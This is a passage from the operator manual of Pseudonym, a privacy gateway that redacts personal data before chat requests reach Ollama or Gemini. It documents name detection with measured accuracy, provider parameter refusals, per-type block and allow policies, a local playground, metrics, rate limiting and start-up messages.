is only that Vitest then does not start (rolldown's binary is gone too,
and nothing fetches it back). The production form above is not affected:
with `--omit=dev` too, esbuild is not installed at all.

**The model files** come from `npm run fetch:model`:

```bash
npm run fetch:model                                  # into models/
npx tsx scripts/fetch-model.ts --dir D:/somewhere     # another root
npx tsx scripts/fetch-model.ts --from <base URL>      # a mirror of the same files
```

It downloads four files (181.5 MB in all, of which the model file is
178.5 MB) from a pinned commit of
`Xenova/bert-base-multilingual-cased-ner-hrl` into
`models/Xenova__bert-base-multilingual-cased-ner-hrl@263e82c06569/`, and
keeps each one only if its size and SHA-256 match the pinned values. On a
mismatch it deletes the download, prints the file's name and both hashes,
and exits with code 1. Files already in place and correct are kept. It
prints the model's licence first (as ruled on 2026-10-11: "Licence", under
"Person names", below).

<a id="name-startup-checks"></a>

**At start-up with names on**, the gateway checks, in this order, and
refuses to start (exit code 1, one line on stderr) at the first that fails:

| Check                                        | Refusal (`code`)           | Also logged |
| -------------------------------------------- | -------------------------- | ----------- |
| The name list is the measured one            | `NAME_LIST_MISMATCH`       |             |
| Each model file is present (a regular file)  | `NAME_MODEL_FILE_MISSING`  | `file`      |
| Each model file has the pinned size and hash | `NAME_MODEL_FILE_MISMATCH` | `file`      |
| The model loads (step 4b)                    | `NAME_MODEL_LOAD_FAILED`   |             |

For example:
`{"fatal":{"name":"NameStartupError","code":"NAME_MODEL_FILE_MISSING","file":"config.json"}}`.
The fix for the two file refusals is `npm run fetch:model`. The gateway
looks for the model under `models/` in the directory it is started from.
Hashing the files takes up to 0.3 s at start-up (the worst of five runs
with the files in the operating system's cache, rounded up; a cold read was
not measured). With names off, none of
this runs.

## Person names (Phase 6b, 2026-10-07; ADR-035, ADR-036, ADR-037)

Names are **off by default**. With them off, a name in a message is sent
to the provider as written. Turn them on only if you accept what they
cost: they are slow, and they wrongly redact some ordinary words.

### Turning them on

1. Install the default way (`npm install` or `npm ci`): the runtime
   (`onnxruntime-node` 1.30.0, `@huggingface/tokenizers` 0.2.0) comes as an
   optional dependency, about 303 MB on Windows. `--omit=optional` leaves
   it out; with names on, the gateway then refuses to start. **On Linux
   x64**, install with `ONNXRUNTIME_NODE_INSTALL=skip` set (as CI does):
   without it the runtime's install script also downloads about 274 MB of
   GPU provider libraries from NuGet, which names never load (measured,
   ADR-036).
2. `npm run fetch:model`: four files, 181.5 MB in all (the model file is
   178.5 MB), from a pinned commit of
   `Xenova/bert-base-multilingual-cased-ner-hrl`, each kept only if its
   SHA-256 matches (licence: below).
3. Set `PSEUDONYM_NAMES=true` and start the gateway.

At start-up the gateway checks the name list, then the model files, then
starts the model in a worker thread of its own. If any of them fails it
does not start: one line on stderr and exit code 1, with the codes in the
step 4a table above (`NAME_MODEL_LOAD_FAILED` when the runtime is missing
or the model does not load). Starting takes up to 1.7 s more than with
names off on a laptop CPU (the worst of three runs, rounded up; ADR-036,
step 4b). The first start after an install can take up to 14 s, names on
or off (the worst of three fresh installs, 13.2 s, rounded up; bug-log
66): allow for it in anything that waits for the gateway.

### Licence

As ruled on 2026-10-11 (ADR-036, licence amendment). This is not legal
advice.

- **The files state no licence.** Xenova's repository, which the files are
  downloaded from, gives none at the pinned commit. They are used on the
  strength of its card's statement that they are
  [Davlan's model](https://huggingface.co/Davlan/bert-base-multilingual-cased-ner-hrl)
  (AFL-3.0) converted to ONNX. Davlan's model is a fine-tune of Google's
  multilingual BERT (`google-bert/bert-base-multilingual-cased`,
  Apache-2.0). If the card's statement were wrong, there would be no stated
  licence for these files.
- **The files are never in this repository or the Docker image.** `npm run
fetch:model` downloads them and prints the licence and its link
  (`https://opensource.org/license/afl-3-0-php`) first. Pseudonym's own MIT
  `LICENSE` is not affected, since the model is not bundled.
- **What AFL-3.0 asks of whoever runs it for others.** AFL-3.0 treats
  running the model for other people over a network as distribution.
  Whoever does so keeps its notices and does not use the licensor's name to
  endorse anything. They also make a reasonable effort to obtain their
  users' assent to the licence. The licence ends for anyone who sues
  claiming the model infringes a patent. These conditions fall on whoever
  deploys Pseudonym with names on.
- **The training data's terms were not checked.** Davlan's card lists
  these training sets:
  - CoNLL 2002 and 2003
  - ANERcorp
  - Europeana Newspapers
  - I-CAB
  - Latvian NER
  - Paramopama + Second HAREM
  - MSRA

  Whether a dataset's terms reach a model trained on it is legally
  unsettled. Names are off by default; an operator who switches them on
  should assess those terms for their own use.

### How a name is found

Two finders, joined: a multilingual named-entity model (B in ADR-035,
run on your machine; text never leaves it for this) and a list of given
and family names from Wikidata (F, 718 spellings, Latin and Devanagari).
The model's guesses are kept when it is very sure (0.9 or more), or fairly
sure (0.6 or more) with a word nearby that introduces or addresses a
person ("name", "Mr", "Dear", "Hi", "Regards", and their Hindi and
romanised Hindi equivalents). Each name becomes `[PERSON_1]`,
`[PERSON_2]`… and is restored in the answer, streamed or not, like every
other value. Names are never validated, so any validated value (a card
number, an IFSC code with a known bank) wins where the two overlap.

### What is found, measured

Measured on an **Intel Core i5-12450H**: on the generated set's 612-name
block **501 found (81.8%)**; in the main cases 145 of 153. On the held-out
set, run once: **41 of 45**. On that CPU every name the gateway finds on
the generated set is exactly what the measurement found: `npm run
eval:names` checks it, span by span. So does every machine without the
AVX-512 instructions tried so far. Machines with them find the same one
name more, whatever the CPU model's name ("Which platforms the figures
hold on", below).

### What is not found

- About one name in five on the generated set (111 of 612) and 4 of 45
  on the held-out set.
- **Names in all lower case**: almost never (3 of 59).
- **A name broken by an invisible character** (a soft hyphen or a
  zero-width space inside it) is covered to the end of the word only when
  the model or the list found part of that word; a second word of the
  name is not reached that way (ADR-036, option 2).
- "Asha" and "Asha Rao" in one conversation are two values with two
  placeholders: nothing links a first name to a full name.

### What it takes that is not a name

About 5.85 words in every 1,000 of ordinary text on the generated set
(about one in 170), and words that look like names: on the generated set
most often names of deities (17), places (12), companies (8) and festivals
(6). **Public figures are names and are redacted**, so a question about a
well-known person reaches the provider with a placeholder in place of the
name; there is no allowlist. Over-redaction is a cost to the answer's
quality, not a leak: the value comes back in the answer.

### When names cannot be found

The request is refused with a 503 (`name_detection_unavailable`) and is
**never sent without them**: the model failed, did not answer in time, has
too many requests waiting, or has crashed. The model works on one request
at a time; others wait in a queue.

- A request that runs past the timeout gets its 503, but the model
  finishes the work: a call cannot be interrupted (bug-log 68). Meanwhile
  `GET /health` answers 503 `{"status":"unhealthy"}` and other requests
  wait or are refused; health is ok again when the call ends.
- After a crash every request is refused and health stays unhealthy until
  the gateway is restarted; it does not restart the model itself.

### Settings (read only with names on)

| Variable                     | Default | What it does                                                                                                    |
| ---------------------------- | ------- | --------------------------------------------------------------------------------------------------------------- |
| `PSEUDONYM_NAMES_TIMEOUT_MS` | 202000  | How long a request may wait for its names, queued and running together. Past it: 503, never sent without names. |
| `PSEUDONYM_NAMES_MAX_QUEUE`  | 8       | How many requests may wait while the model works on another. More: 503 at once. 0 means none wait.              |

The timeout's default is derived, not picked: the largest request the
default body limit allows (256 KiB of text) at the slowest speed ever
measured (526 ms per KiB) takes 134.7 s, and 202 s is that with a margin
of 1.5. **If you raise `PSEUDONYM_MAX_BODY_BYTES`**, raise this timeout in
proportion, and know that the model then works for longer on one request
than anything measured, with no way to stop it (ADR-037). The queue's 8 is
a choice: it bounds how many requests wait, not how long.

### What it costs

Measured through the gateway on a laptop (Intel i5-12450H, no GPU;
2026-10-07; each figure is the worst of three runs, rounded up to the
precision shown, never down; ADR-036, step 4b): 0.34 s per KiB of request
text, so 0.15 s added to a 1 KiB request, 1.2 s to 4 KiB, 6 s to 16 KiB
and 23 s to 64 KiB, before the request is sent; 287 MiB more memory while
idle and 369 MiB at its peak.

### Checking it yourself

`npm run test:names` runs the name tests against the real model (it
fails, rather than skipping, without the model), and `npm run eval:names`
sends the 1,998 generated messages the published figures were measured on
through the gateway and checks that it finds exactly the same names. Both
need the model. On GitHub they run in the **Names** workflow, started by
hand (Actions → Names → Run workflow); it fetches the model, or restores
it from a cache that is checked file by file, so a broken cache fails the
run and never changes what is found (ADR-036, Phase 6c).

### Which platforms the figures hold on

The figures were measured on an **Intel Core i5-12450H** under Windows 11
x64. Under a rule written and committed before any Linux run (ADR-036),
the same comparison, span by span:

- **gave exactly the same names on every machine without the AVX-512
  instructions:**
  - the i5-12450H under Linux (Debian 12 in a container, 4 logical CPUs
    against Windows' 12);
  - GitHub runners' **AMD EPYC 7763**;
  - a runner reporting **AMD EPYC 9V74** whose virtual machine hid AVX-512.
- **gave one more name on every machine with them,** the same names byte
  for byte:
  - runners' **Intel Xeon Platinum 8573C** and **Intel Xeon 6973P-C**;
  - a runner reporting the **same AMD EPYC 9V74** model name whose virtual
    machine showed AVX-512.

  The figures: 502 of 612 found (82.0%) against 501 (81.8%), 934
  detections against 933, precision 70.8% and false positives 5.85 per
  1,000 words in both.

**So the split is by instruction set, not by CPU model:** one model name,
the EPYC 9V74, appears on both sides. The Xeons' runs, and one earlier
9V74 run, did not log what their virtual machine showed. Their chips have
AVX-512, so they fit the split, but they are not observations of it.

**The one extra detection.** From the counts, it is a correct name: a
three-part English name in Latin script, in the middle of a sentence. The
main cases' PERSON figure is 145 of 153 either way. Counts cannot rule out
two changes that cancel each other out.

**Why: a hypothesis, not a finding.** The code, the model and every other
pinned input were the same, and the operating system is ruled out. The
likely reason is that the runtime picks its compute kernels by the
instructions the machine offers. That explanation predicted four later
runs' results before they were looked at (three of those predictions
written down in advance), including both 9V74 runs. It is still not shown:
no run has looked at which kernels were chosen.

The published figures stay as measured, the other figures are reported
beside them, and the held-out figure (41 of 45) is not re-run on any other
machine. Speed differs a great deal more than the names. As ranges, from
the lowest to the highest run recorded on each kind of machine (a spread,
not a cost; ADR-036, ADR-049): 308.2–331.9 ms per KiB on the i5-12450H
under Windows, 450.7 on it under Linux with 4 CPUs, 292.1–306.4 on the
GitHub machines without AVX-512, and 147.0–157.0 on those with it.

## Providers (Phase 7, 2026-10-07 to 2026-10-11; ADR-041)

Pseudonym sends each redacted request to one provider, chosen by
`PSEUDONYM_PROVIDER`. There are two: Ollama, a model running on your own
machine, and Gemini, Google's hosted models. Both are called through the
same OpenAI-compatible adapter. Each has a profile of its own, and the
profile holds what was measured about that provider.

### Choosing one

| Setting                        | Ollama                                         | Gemini                                                                 |
| ------------------------------ | ---------------------------------------------- | ---------------------------------------------------------------------- |
| `PSEUDONYM_PROVIDER`           | `ollama` (the default)                         | `gemini`                                                               |
| `PSEUDONYM_PROVIDER_BASE_URL`  | defaults to `http://localhost:11434/v1`        | defaults to `https://generativelanguage.googleapis.com/v1beta/openai/` |
| `PSEUDONYM_PROVIDER_API_KEY`   | optional; a local Ollama ignores it            | required: without it Pseudonym refuses to start                        |
| `PSEUDONYM_MODEL`              | required, e.g. `qwen3:4b-instruct-2507-q4_K_M` | required, e.g. `gemini-3.5-flash-lite`                                 |
| Parameters measured as refused | none                                           | for `gemini-3.5-flash-lite` only (below)                               |
| Where your redacted text goes  | your machine                                   | Google's servers, under Google's terms (below)                         |

`PSEUDONYM_PROVIDER_BASE_URL` replaces the default when set. It must be an
`http://` or `https://` URL, and with a key set, a plain `http://` URL must
point at this machine ("Start-up messages", below). Every other setting
(the timeout, the size limits, restoration safety) works the same way for
both.

### What was measured, and against what

Google calls its OpenAI-compatible endpoint "still in beta". Everything
this manual says about Gemini was measured against that compatibility
layer, between 2026-10-07 and 2026-10-13 (UTC), and recorded in
`test/fixtures/gemini-7b/`. It was **not** measured against OpenAI's own
API, which this project does not call because it costs money. What
OpenAI's specification asks of a provider is checked another way: a
strict fake provider in the test suite, written to that specification
(ADR-041 sections 5 and 9). Only synthetic data was ever sent to Google
(ADR-009).

What the recordings showed, and what Pseudonym does about it:

- Gemini adds `extra_content` (a `thought_signature`) to every answer. It
  is stripped and only counted in the log ("Logs", under Phase 3).
- With `include_usage`, Gemini sends `usage` on every chunk. The last one
  is passed on ("Where the token counts come from", under Phase 4b).
- Gemini refused some parameters for `gemini-3.5-flash-lite`. Pseudonym
  refuses them itself, before sending anything (below).
- No Gemini answer named a refusal in a `refusal` field ("What comes back",
  under Phase 3).

### The `models/` prefix

Google's own model list gives every model's id with a leading `models/`
(`models/gemini-3.5-flash-lite`). The profile's entries use the bare name,
and the measurements sent the bare name. **The configured model must match
an entry exactly.** If `PSEUDONYM_MODEL` differs from a model in the
profile only by a leading `models/`, either way round, Pseudonym starts,
but prints a warning ("Start-up messages", below). Requests for that model
are then not checked against the measured refusals. A refused parameter is
sent to Google, and Google's 400 comes back as `provider_rejected_request`
after the redacted request has already gone out. Use the name exactly as
the profile has it.

### Parameters a model is measured refusing

For a provider and model with measured refusals, a request that carries a
refused parameter is answered with a 400 **at once**: before name
detection, before redaction, before anything is sent. **A refused request
sends nothing to the provider.** Four fields can have entries:
`seed`, `frequency_penalty`, `presence_penalty` and `reasoning_effort`.
Every entry rests on a recorded probe of that model, and a test checks
each entry against its recording. Today there are entries only for Gemini's
`gemini-3.5-flash-lite` (recorded 2026-10-09, 2026-10-10 and 2026-10-13,
UTC):

| Field               | Refused when                    | `code`                  | `message`                                                                                                                          |
| ------------------- | ------------------------------- | ----------------------- | ---------------------------------------------------------------------------------------------------------------------------------- |
| `seed`              | set, at any value               | `unsupported_parameter` | `seed is not supported by the configured provider and model`                                                                       |
| `frequency_penalty` | set, at any value               | `unsupported_parameter` | `frequency_penalty is not supported by the configured provider and model`                                                          |
| `presence_penalty`  | set to anything but 0           | `unsupported_value`     | `presence_penalty must be 0 or unset for the configured provider and model`                                                        |
| `reasoning_effort`  | set to `none`, `xhigh` or `max` | `unsupported_value`     | `reasoning_effort does not support this value for the configured provider and model; supported values: minimal, low, medium, high` |

The answer is an ordinary OpenAI-shaped error, with `param` naming the
field:

```json
{
  "error": {
    "message": "seed is not supported by the configured provider and model",
    "type": "invalid_request_error",
    "param": "seed",
    "code": "unsupported_parameter"
  }
}
```

- A field left out or set to `null` is never refused: it is not sent.
- If a request carries more than one refused field, the first in the order
  of the table is reported.
- The message names the field, never the provider, the model or the value
  sent. A `reasoning_effort` refusal also names the values this model
  accepts. It can, because all seven values the gateway accepts for that
  field have been measured on this model: `minimal`, `low`, `medium` and
  `high` were each accepted once (2026-10-09 UTC), and `none`, `xhigh` and
  `max` were refused. A test checks that the two lists together cover
  every value, each with its recording.
- `unsupported_parameter` and `unsupported_value` are codes OpenAI's API
  has been seen returning, but they are not in OpenAI's documentation
  (checked 2026-10-11).
- `reasoning_effort: "none"` is refused since 2026-10-14. A registered
  pair of calls settled it: the same request was answered 200 without the
  field and 400 with `none`. Google's own error messages still list `none`
  as valid; Pseudonym follows the measurement.
- **Any other model has no entries**, another Gemini model included, and
  so does Ollama. A parameter such a model refuses is sent; the provider's
  400 comes back as `provider_rejected_request` ("the provider rejected the
  request", `param` null), and is logged once at `warn` with the provider's
  name and the status, never either body.

### Google's free tier

Gemini's API terms (`https://ai.google.dev/gemini-api/terms`, last
modified 2026-04-28) say this about the Unpaid Services, the free tier.
These are the passages the project recorded, word for word (ADR-041,
sections 4 and 16):

> Google uses the content you submit … to provide, improve, and develop
> Google products

(read 2026-10-07; the "…" marks words the record leaves out)

> human reviewers may read, annotate, and process your API input and
> output

(read 2026-10-07)

> Do not submit sensitive, confidential, or personal information to the
> Unpaid Services

(read 2026-10-11)

The record holds these passages, not a full copy of the terms. Read the
terms themselves before sending anything. Pseudonym narrows that exposure;
it does not remove it. A value it misses is sent as written, and with
names off, the default, so is every person name. The README's threat
model, "Google's free tier", gives the measured figures.

## A policy per type (2026-12-01, ADR-057)

By default every detected value is redacted. Two variables change that,
per type and per value. Both are read at start-up only.

### Blocking a type

```
PSEUDONYM_POLICY=AADHAAR:block,CARD:block
```

A request with a value detected as a blocked type anywhere in it (any
message of the history, or `stop`) is refused, and nothing is sent to
the provider. Streamed or not, the answer is the same 422, before any
stream starts:

```json
{
  "error": {
    "message": "the request contains values of a type this gateway does not send: AADHAAR, CARD",
    "type": "invalid_request_error",
    "param": null,
    "code": "blocked_by_policy"
  }
}
```

It names every blocked type found, once each, never a value or where it
was. Two things follow from blocking what is detected:

- **A false positive blocks too.** Whatever would have been redacted as
  that type blocks the request, including a match found only through a
  keyword. `NUMBER:block` blocks every long number nothing else claimed.
- **A blocked value in an old message blocks every later request** of
  that conversation, since the client sends the whole history each time.
  The user has to remove it from the history.

### Allowing a type

```
PSEUDONYM_POLICY=IP:allow
```

A value detected as an allowed type is sent as written. That never lets
another type through:

- Any other type's detection over it still wins, even one with exactly
  its span: some IPv4 addresses are also valid mobile numbers, digit for
  digit, and with `IP:allow` those are still redacted, as phone numbers.
- An allowed value with a letter in it (an email address, a UPI ID) still
  has its long numbers redacted as `NUMBER`: with `EMAIL:allow`,
  `a.<12 digits>@example.com` is sent as `a.[NUMBER_1]@example.com`
  (bug-log 80). One written in digits and separators alone (a phone
  number, a card, an IPv4 address) is sent whole.
- The cost is the other way: sometimes a value of an allowed type is
  still redacted, as another type. That is over-redaction, never a leak.
  For example, with `IP:allow` the documentation address `203.0.113.100`
  and those above it are still redacted, as phone numbers: their digits
  form valid Indian landline numbers (checked 2026-12-18).

`NUMBER:allow` turns the safety net off. `PERSON` cannot be allowed: with
names on that is the same as names off, which is the way to do it.

### Allowing single values

```
PSEUDONYM_ALLOW_VALUES=EMAIL:support@example.com,PHONE:+918012345678
```

A detection whose type and value match an entry is sent as written; the
rest of that type is still redacted. Values are compared the way
redaction compares them (ADR-013): `+91 80 1234 5678` and `080-1234 5678`
match `PHONE:+918012345678`; an email address matches in any case; a
`NUMBER` must be written the same, except for hyphens and dashes. A
longer value that contains it does not match (`xsupport@example.com`),
nor the same digits detected as another type (a phone number inside a
UPI ID). An allowed value is checked before a block, so
`PSEUDONYM_POLICY=EMAIL:block` with one allowed address refuses every
address but that one. A value cannot contain a comma. Split at the first
colon, so `IP:2001:db8::1` is one IPv6 address.

**A value that can never match** (since 2026-12-18, ADR-057 amendment).
At start-up each allowed value is checked: detected on its own, or right
after a keyword for its type (`passport `, `password=` and so on), is it
exactly one value of the type it is listed under? If not, it can never
match, and a `policy warning:` line names the type and how many such
values it has, never the values. The gateway still starts, and those
values are redacted as usual. Typical causes: a typo (`PHONE:12345`), or a
value the gateway reads as another type (a long number listed as
`NUMBER` that is also a valid phone number is read as a phone number;
list it as `PHONE`). Passing the check does not promise every use matches: a value
that needs a keyword matches only where one is near it. `PERSON` values
are not checked, since that needs the name model.

### What refuses to start

The message names the variable, never its value: an unknown type or
action (both are case-sensitive: `AADHAAR:block`, not `aadhaar:Block`),
a type listed twice, an entry that is not `TYPE:something`, and `PERSON`
in either variable with names off, or `PERSON:allow` with names on. An
empty variable is the same as an unset one.

At start-up a `policy:` line says what is blocked and allowed, and how
many values per type are allowed ("Start-up messages", below).

### What the promise covers

The promise holds for the default policy. An allowed type or value is
sent as written by the operator's choice. A blocked type is never sent.
Both are in the [threat model](threat-model.md). What allowing a type
must never do, send a value of another type, has its own no-leak test
(`no-leak-policy.test.ts`, [testing guide](testing-guide.md)).

## The playground (2026-12-01, ADR-059)

```
npm run playground          # then open http://127.0.0.1:4000/
```

Starts, on 127.0.0.1 only: the real gateway, a stub provider in place of a
model, and a page. Type a message or press **New example** (a synthetic
message from the seeded generators), choose how the stub answers, and
send. Four panels show what you sent, what the provider saw, what it
answered and what came back, with placeholders highlighted.

| The stub answers with | What it shows                                                                                                                                |
| --------------------- | -------------------------------------------------------------------------------------------------------------------------------------------- |
| an echo               | Placeholders out, real values back                                                                                                           |
| loose rewrites        | Tolerant restoration: `[card_1]`, `[Email 1]`, `PAN_1`, `Upi_1` are all restored                                                             |
| an injection attempt  | Restoration safety: the value is restored in the text, never inside the image or link URL (the attack in "Restoration safety")               |
| **stream** ticked     | The stub streams in 3-character chunks that split placeholders; the two lists show the chunks the provider sent and the fewer the client got |

- `PSEUDONYM_POLICY` and `PSEUDONYM_ALLOW_VALUES`, if set in the shell,
  apply to its gateway: `PSEUDONYM_POLICY=CARD:block npm run playground`
  shows the 422 and "the gateway never called the provider".
- Person names are off, so they pass through as written; the example's
  first name shows that gap.
- `PLAYGROUND_PORT` changes the page's port (4000 by default; a port
  number from 0 to 65535, or it refuses to start). The gateway and the
  stub take any free port.
- The page server answers only requests addressed to `127.0.0.1` or
  `localhost` on its own port, sent from its own page (since 2026-12-18):
  any other `Host` gets a 403, so a web page cannot reach it by pointing
  its own name at 127.0.0.1 (DNS rebinding); a request whose `Origin` is
  another site gets a 403; and anything but JSON gets a 415.
- It shows what the code does with each shape, not what a real model
  writes: that is measured in "What a real model does with placeholders".
- A development tool: not in the Docker image, never reachable from
  another machine.

## The detection pool (2026-12-19, ADR-061)

Detection runs in a few worker threads, not on the thread that serves
HTTP. Before, a burst of large requests held that thread for seconds:
nothing else was served, `/health` included, and requests failed
(bug-log 79). Now:

- **Where the work goes.** Each request's texts are analysed in a thread
  (`PSEUDONYM_DETECTION_WORKERS`, default CPUs minus one, 1 to 4). The
  placeholders, the policy and restoration stay on the main thread; the
  mapping of placeholders to values never crosses to a thread.
- **Overload is a 503, never a leak.** When every thread is busy and
  `PSEUDONYM_DETECTION_MAX_QUEUE` requests are already waiting (64), or a
  request is not analysed within `PSEUDONYM_DETECTION_TIMEOUT_MS`
  (30 s), it gets `503 detection_unavailable` with `Retry-After: 2`, and
  nothing is sent to the provider. OpenAI's SDKs retry it on their own.
- **Threads that fail.** A thread still working at the deadline is
  stopped and replaced; one that crashes is replaced. One that cannot
  start is not, and the gateway does not start unless all of them do.
  `/health` says unhealthy if none is left.
- **What it does not do.** A request is not faster on its own; requests
  are analysed in parallel, up to the thread count. Each thread holds its
  own copy of the detectors in memory.

## Metrics (2026-12-01, ADR-058)

Off by default. `PSEUDONYM_METRICS=true` adds `GET /metrics` in the
Prometheus text format. With `PSEUDONYM_GATEWAY_TOKEN` set it needs the
same `Authorization: Bearer <token>` as chat; without a token it is as
open as chat, and start-up warns if the gateway listens off loopback.

```
curl -H "Authorization: Bearer $TOKEN" http://localhost:3000/metrics
```

| Series                                     | What it counts                                                                                                                      |
| ------------------------------------------ | ----------------------------------------------------------------------------------------------------------------------------------- |
| `pseudonym_requests_total{status,stream}`  | Chat requests answered, by HTTP status; `stream` is `true`, `false`, or `unknown` (refused before the body was parsed)              |
| `pseudonym_values_redacted_total{type}`    | Distinct values replaced by a placeholder, per request, by type                                                                     |
| `pseudonym_requests_blocked_total{type}`   | Requests the policy refused, once per blocked type found ("A policy per type")                                                      |
| `pseudonym_stream_outcomes_total{outcome}` | Streams that started, by how they ended: `completed`, `failed` (an `error` event after the 200) or `client_left` (since 2026-12-18) |
| `pseudonym_request_duration_seconds`       | Histogram of whole chat requests, provider and stream included (5 ms to 120 s)                                                      |
| `pseudonym_redaction_duration_seconds`     | Histogram of the redaction step per request, the detection pool's queue and thread included (1 ms to 10 s; ADR-061)                 |
| `pseudonym_event_loop_delay_seconds{stat}` | `p50`, `p99` and `max` event-loop delay since the last scrape                                                                       |

How to read them:

- **Nothing from a request is in them.** Every label is a type name, a
  status code or a fixed word; the integration test plants values in
  requests and checks none appears.
- **A value is counted on every request it is in.** A client resends the
  whole history, so a card mentioned once is counted again on every
  follow-up: these are values redacted, not people or cards.
- **A stream's status is sent before it can fail.** A streamed answer
  that fails part-way is a 200 in `pseudonym_requests_total` and a
  `failed` in `pseudonym_stream_outcomes_total`; alert on the second.
- **Not counted:** a request that is not streamed whose client leaves
  before the answer ends (a streamed one is counted as `client_left`),
  `/health`, `/metrics` itself, and unknown paths.
- **Each process counts for itself,** from 0 at start: sum across
  replicas in Prometheus. The event-loop figures are reset at each
  scrape, so scrape each gateway from one place.
- **Counts per type are a weak side channel.** On a quiet gateway "one
  Aadhaar number at 10:03" can point at one person's request; that is
  why they are off by default and behind the token
  ([threat model](threat-model.md)).

## Rate limit (2026-12-25, ADR-066)

Off by default. `PSEUDONYM_RATE_LIMIT_PER_MINUTE=60` lets each client
address send 60 chat requests a minute; the next gets a `429` with code
`rate_limit_exceeded` and a `Retry-After` in seconds, before the token is
checked and before the body is read. `/health` and `/metrics` are not
limited. The window is fixed and in memory, so a restart clears it.

Use it when clients reach the gateway directly. Behind a reverse proxy
every request comes from the proxy's address, so the limit would apply to
all clients together: set the limit in the proxy instead.

## Start-up messages

Written to standard error. None of them prints a key, a URL or any request
text. Those that refuse to start exit with code 1.

| Message                                                                                                                                                                                                                                | Cause                                                                                                                                                                                                                                                                                                                                                                                                                                                                                 | Starts? |
| -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------- |
| `Invalid environment variables: <names>`                                                                                                                                                                                               | One or more variables are wrong. Lists their names, comma-separated, never their values. Among the causes: `PSEUDONYM_MODEL` unset (it has no default), `PSEUDONYM_PROVIDER=gemini` with no key (`PSEUDONYM_PROVIDER_API_KEY`), and a key with a plain `http://` base URL off this machine (`PSEUDONYM_PROVIDER_BASE_URL`), and a client token shorter than 32 characters or with a character outside `A-Z a-z 0-9 - . _ ~ + /` (then `=` only at the end; `PSEUDONYM_GATEWAY_TOKEN`) | No      |
| `hardening off: PSEUDONYM_DISABLE_HARDENING=true; dumps and the debugger are not checked`                                                                                                                                              | `PSEUDONYM_DISABLE_HARDENING=true` (ADR-047). Only for development on Linux                                                                                                                                                                                                                                                                                                                                                                                                           | Yes     |
| `hardening warning: core dumps, crash dumps and debugger attach cannot be verified on <platform>; production is supported on Linux only`                                                                                               | Any platform but Linux, as Node names it (`win32` for Windows, `darwin` for macOS)                                                                                                                                                                                                                                                                                                                                                                                                    | Yes     |
| `hardening warning: the host pipes core dumps to a handler, which ignores the core size limit; disable core dump storage on the host`                                                                                                  | Linux, and `/proc/sys/kernel/core_pattern` starts with `\|`                                                                                                                                                                                                                                                                                                                                                                                                                           | Yes     |
| `hardening problem: <flag> must not be set in production`                                                                                                                                                                              | A debugger, heap-snapshot or diagnostic-report flag in the command line or `NODE_OPTIONS` (`--inspect`, `--inspect-brk`, `--inspect-wait`, `--heapsnapshot-signal`, `--heapsnapshot-near-heap-limit`, `--report-on-signal`, `--report-on-fatalerror`, `--report-uncaught-exception`, `--abort-on-uncaught-exception`)                                                                                                                                                                 | No      |
| `hardening problem: --disable-sigusr1 must be set in production (SIGUSR1 starts the inspector)`                                                                                                                                        | Linux, started without `--disable-sigusr1` (`npm run dev` does not pass it)                                                                                                                                                                                                                                                                                                                                                                                                           | No      |
| `hardening problem: core dumps must be disabled (ulimit -c 0)`                                                                                                                                                                         | Linux, core dump size limit not 0                                                                                                                                                                                                                                                                                                                                                                                                                                                     | No      |
| `hardening problem: could not read the core dump size limit`                                                                                                                                                                           | Linux, `/proc/self/limits` unreadable or without that line                                                                                                                                                                                                                                                                                                                                                                                                                            | No      |
| `provider warning: PSEUDONYM_MODEL "<model>" differs only by a leading "models/" from "<profiled model>", which the <provider> profile has measured refusals for; requests for this model are not checked against them before sending` | The `models/` prefix ("Providers", above)                                                                                                                                                                                                                                                                                                                                                                                                                                             | Yes     |
| `provider warning: PSEUDONYM_PROVIDER_BASE_URL is a plain http:// loopback address and PSEUDONYM_PROVIDER_API_KEY is set: the key is sent unencrypted, in the Authorization header, to a local address`                                | A key, and a plain `http://` base URL on this machine (`localhost`, 127.0.0.0/8 or `[::1]`, as the URL parser reads the host)                                                                                                                                                                                                                                                                                                                                                         | Yes     |
| `client problem: PSEUDONYM_GATEWAY_TOKEN is unset and HOST "<host>" is not a loopback address: set PSEUDONYM_GATEWAY_TOKEN (at least 32 characters), or set PSEUDONYM_ALLOW_NO_TOKEN=true to serve anyone who can reach the port`      | No client token, `HOST` is not `localhost`, 127.0.0.0/8 or `::1`, and no `PSEUDONYM_ALLOW_NO_TOKEN=true`. A container started without a token gets it, since the image sets `HOST=0.0.0.0` (ADR-052 amendment)                                                                                                                                                                                                                                                                        | No      |
| `client warning: PSEUDONYM_GATEWAY_TOKEN is unset and HOST "<host>" is not a loopback address: anyone who can reach the port can send requests with the provider's key`                                                                | The same state, started anyway with `PSEUDONYM_ALLOW_NO_TOKEN=true` (ADR-052)                                                                                                                                                                                                                                                                                                                                                                                                         | Yes     |
| `policy: blocked (refused, never sent): <types>; allowed (sent as written): <types>; allowed values: <type> <count>, …`                                                                                                                | `PSEUDONYM_POLICY` or `PSEUDONYM_ALLOW_VALUES` changes something ("A policy per type", above). Only the parts that apply are printed; values are counted, never shown                                                                                                                                                                                                                                                                                                                 | Yes     |
| `policy warning: PSEUDONYM_ALLOW_VALUES has values never detected as the type they are listed under (<type> <count>, …): they never match, and are redacted as usual`                                                                  | An allowed value that is not one value of its type as the gateway reads it ("A value that can never match", above; ADR-057 amendment). Types and counts only, never a value                                                                                                                                                                                                                                                                                                           | Yes     |
| `metrics warning: PSEUDONYM_METRICS=true and PSEUDONYM_GATEWAY_TOKEN is unset on HOST "<host>": anyone who can reach the port can read the request counts per type at /metrics`                                                        | Metrics on, no client token, and `HOST` is not a loopback address ("Metrics", above; ADR-058)                                                                                                                                                                                                                                                                                                                                                                                         | Yes     |
| `names warning: ONNX Runtime's telemetry cannot be turned off on Windows; see the README's threat model, "Disclosed: a dependency's telemetry"`                                                                                        | Names on, on Windows ("Running in a container", below)                                                                                                                                                                                                                                                                                                                                                                                                                                | Yes     |
| `{"fatal":{"name":"NameStartupError","code":"…"}}`                                                                                                                                                                                     | Names on, and the name list, a model file or the model is wrong or missing (codes in the [step 4a table](#name-startup-checks))                                                                                                                                                                                                                                                                                                                                                       | No      |
